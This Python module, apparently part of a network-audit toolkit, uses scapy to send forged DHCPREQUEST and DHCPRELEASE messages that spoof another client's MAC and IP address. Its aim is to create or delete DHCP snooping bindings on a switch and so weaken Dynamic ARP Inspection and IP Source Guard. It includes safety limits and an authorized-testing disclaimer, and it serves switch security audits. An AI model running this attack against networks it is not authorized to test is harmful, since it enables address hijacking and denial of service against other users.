"""DHCP snooping binding abuse: send client DHCP messages that try to create or remove bindings.

DHCP snooping builds a binding table from the server's replies on trusted ports and checks the
client messages that arrive on untrusted ports. Other controls, such as Dynamic ARP Inspection
and IP Source Guard, rely on that table. A switch that accepts a client message from an untrusted
port, with a client MAC and address the port does not hold, can be led to create a binding for
someone else's identity or to remove one.

This module sends two kinds of client message from the operator's port:

  request   DHCPREQUEST for a chosen client MAC and a chosen address (option 50). A switch that
            records a binding from it creates an entry for an address this port does not hold.
  release   DHCPRELEASE for a chosen client MAC and address (ciaddr). A switch that honours it
            removes the binding the other client holds.

The Ethernet source is this interface's MAC, and the DHCP client hardware address is the chosen
one. That mismatch is the case the audit tests: a switch with MAC verification drops it. The
module does not read the switch's binding table and does not decide whether an accepted message
is a finding.

Intended only for networks you own or are explicitly authorized to test.
"""

from __future__ import annotations

import ipaddress
import random
import threading
from collections.abc import Callable
from dataclasses import dataclass, replace
from typing import Any

from scapy.all import BOOTP, DHCP, IP, UDP, Ether, sendp
from scapy.packet import Packet

from macabre.attacks.common import BROADCAST_MAC, Runner, normalize_unicast_mac, read_interface_mac, run_command

SERVER_PORT = 67
CLIENT_PORT = 68
MODES = ("request", "release")
MAX_MESSAGES = 100
MIN_INTERVAL = 0.2  # seconds


@dataclass(frozen=True)
class DhcpSnoopingBindingAbuseConfig:
    iface: str                          # attacker interface, on the untrusted port under test
    mode: str                           # "request" or "release"
    client_mac: str                     # the client MAC written in the DHCP message (required)
    client_ip: str                      # the address requested or released (required)
    server_ip: str                      # the DHCP server's address, also the server identifier (required)
    count: int = 1                      # messages to send
    interval: float = 1.0               # seconds between messages
    dry_run: bool = False               # build messages but do not send them

    def __post_init__(self) -> None:
        if self.mode not in MODES:
            raise ValueError("Mode must be 'request' or 'release'.")
        normalize_unicast_mac(self.client_mac)
        for name, value in (("Client address", self.client_ip), ("Server address", self.server_ip)):
            try:
                ipaddress.IPv4Address(value)
            except ValueError as exc:
                raise ValueError(f"{name} must be an IPv4 address.") from exc
        if not 1 <= self.count <= MAX_MESSAGES:
            raise ValueError(f"Count must be between 1 and {MAX_MESSAGES}.")
        if self.interval < MIN_INTERVAL:
            raise ValueError(f"Interval must be at least {MIN_INTERVAL} s.")


@dataclass
class DhcpSnoopingBindingAbuseStats:
    sender_mac: str = ""
    sent: int = 0
    status: str = ""


def build_message(config: DhcpSnoopingBindingAbuseConfig, sender_mac: str, xid: int) -> Packet:
    """DHCPREQUEST or DHCPRELEASE for the chosen client, sent from `sender_mac`."""
    sender = normalize_unicast_mac(sender_mac)
    client_mac = normalize_unicast_mac(config.client_mac)
    chaddr = bytes.fromhex(client_mac.replace(":", "")).ljust(16, b"\x00")
    if config.mode == "request":
        return (
            Ether(src=sender, dst=BROADCAST_MAC)
            / IP(src="0.0.0.0", dst="255.255.255.255")
            / UDP(sport=CLIENT_PORT, dport=SERVER_PORT)
            / BOOTP(op=1, xid=xid, chaddr=chaddr)
            / DHCP(options=[
                ("message-type", "request"),
                ("requested_addr", config.client_ip),
                ("server_id", config.server_ip),
                "end",
            ])
        )
    return (
        Ether(src=sender, dst=BROADCAST_MAC)
        / IP(src=config.client_ip, dst=config.server_ip)
        / UDP(sport=CLIENT_PORT, dport=SERVER_PORT)
        / BOOTP(op=1, xid=xid, chaddr=chaddr, ciaddr=config.client_ip)
        / DHCP(options=[
            ("message-type", "release"),
            ("server_id", config.server_ip),
            "end",
        ])
    )


def run_dhcp_snooping_binding_abuse(
    config: DhcpSnoopingBindingAbuseConfig,
    stop_event: threading.Event,
    on_progress: Callable[[DhcpSnoopingBindingAbuseStats], None],
    run: Runner | None = None,
    rng: random.Random | None = None,
    send: Callable[..., Any] | None = None,
) -> DhcpSnoopingBindingAbuseStats:
    """Send `count` messages of the chosen mode, one every `interval` seconds, until done or stopped."""
    run = run or run_command
    rng = rng or random.Random()
    send = send or sendp

    if config.dry_run:
        verb = "DHCPREQUEST" if config.mode == "request" else "DHCPRELEASE"
        stats = DhcpSnoopingBindingAbuseStats(
            status=(
                f"Dry run: would send {config.count} {verb} message(s) for {config.client_ip} "
                f"({config.client_mac}) to {config.server_ip}. Nothing sent."
            ),
        )
        on_progress(replace(stats))
        return stats

    sender_mac = read_interface_mac(config.iface, run)
    stats = DhcpSnoopingBindingAbuseStats(sender_mac=sender_mac)
    for _ in range(config.count):
        if stop_event.is_set():
            return stats
        send(build_message(config, sender_mac, rng.getrandbits(32)), iface=config.iface, verbose=False)
        stats.sent += 1
        on_progress(replace(stats))
        if stop_event.wait(config.interval):
            return stats
    return stats
